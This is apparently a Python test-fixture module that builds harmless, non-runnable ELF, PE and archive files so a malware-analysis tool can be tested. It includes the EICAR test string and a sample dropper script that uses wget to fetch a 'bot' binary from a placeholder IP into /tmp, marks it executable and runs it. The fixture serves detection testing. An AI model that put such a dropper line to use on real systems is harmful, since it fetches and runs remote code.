"""Builds harmless files that look like malware to the analysis."""

import io
import struct
import tarfile
import zipfile

# In two parts, so that virus scanners leave the source code alone.
EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-" + b"ANTIVIRUS-TEST-FILE!$H+H*"

DROPPER = b"""#!/bin/sh
cd /tmp
wget http://203.0.113.9/bins/bot -O bot
chmod 777 bot
./bot ssh.wget
"""


def elf(
    content: bytes = b"",
    *,
    machine: int = 62,
    bits: int = 64,
    big_endian: bool = False,
    kind: int = 2,
    flags: int = 5,
) -> bytes:
    """An ELF file with one segment that holds ``content``. It cannot run."""
    order = ">" if big_endian else "<"
    header_size, segment_size = (64, 56) if bits == 64 else (52, 32)
    start = header_size + segment_size
    total = start + len(content)
    ident = b"\x7fELF" + bytes([2 if bits == 64 else 1, 2 if big_endian else 1, 1]) + bytes(9)
    word = "Q" if bits == 64 else "I"
    header = ident + struct.pack(
        f"{order}HHI{word}{word}{word}IHHHHHH",
        kind,
        machine,
        1,
        0x400000 + start,
        header_size,
        0,
        0,
        header_size,
        segment_size,
        1,
        0,
        0,
        0,
    )
    if bits == 64:
        segment = struct.pack(
            f"{order}IIQQQQQQ", 1, flags, 0, 0x400000, 0x400000, total, total, 0x1000
        )
    else:
        segment = struct.pack(
            f"{order}IIIIIIII", 1, 0, 0x400000, 0x400000, total, total, flags, 0x1000
        )
    return header + segment + content


def pe(content: bytes = b"\xc3", *, characteristics: int = 0x60000020, dll: bool = False) -> bytes:
    """A 32-bit PE file with one section that holds ``content``. It cannot run."""
    dos = b"MZ" + bytes(58) + struct.pack("<I", 0x40)
    flags = 0x0102 | (0x2000 if dll else 0)
    coff = struct.pack("<HHIIIHH", 0x14C, 1, 0, 0, 0, 224, flags)
    size = (len(content) + 511) // 512 * 512
    optional = struct.pack(
        "<HBBIIIIIIIIIHHHHHHIIIIHHIIIIII",
        0x10B, 14, 0, size, 0, 0, 0x1000, 0x1000, 0x2000, 0x400000, 0x1000, 0x200,
        6, 0, 0, 0, 6, 0, 0, 0x1000 + (size + 0xFFF) // 0x1000 * 0x1000, 0x200, 0,
        2, 0, 0x100000, 0x1000, 0x100000, 0x1000, 0, 16,
    ) + bytes(128)  # fmt: skip
    section = struct.pack(
        "<8sIIIIIIHHI", b".text", len(content), 0x1000, size, 0x200, 0, 0, 0, 0, characteristics
    )
    head = dos + b"PE\0\0" + coff + optional + section
    return head.ljust(0x200, b"\0") + content.ljust(size, b"\0")


def tar(files: dict[str, bytes], *, mode: str = "w") -> bytes:
    output = io.BytesIO()
    with tarfile.open(fileobj=output, mode=mode) as archive:  # type: ignore[call-overload]
        for name, data in files.items():
            item = tarfile.TarInfo(name)
            item.size = len(data)
            archive.addfile(item, io.BytesIO(data))
    return output.getvalue()


def zip_(files: dict[str, bytes]) -> bytes:
    output = io.BytesIO()
    with zipfile.ZipFile(output, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, data in files.items():
            archive.writestr(name, data)
    return output.getvalue()


def ar(files: dict[str, bytes]) -> bytes:
    output = bytearray(b"!<arch>\n")
    for name, data in files.items():
        output += f"{name:<16}{0:<12}{0:<6}{0:<6}{100644:<8}{len(data):<10}`\n".encode()
        output += data + b"\n" * (len(data) % 2)
    return bytes(output)
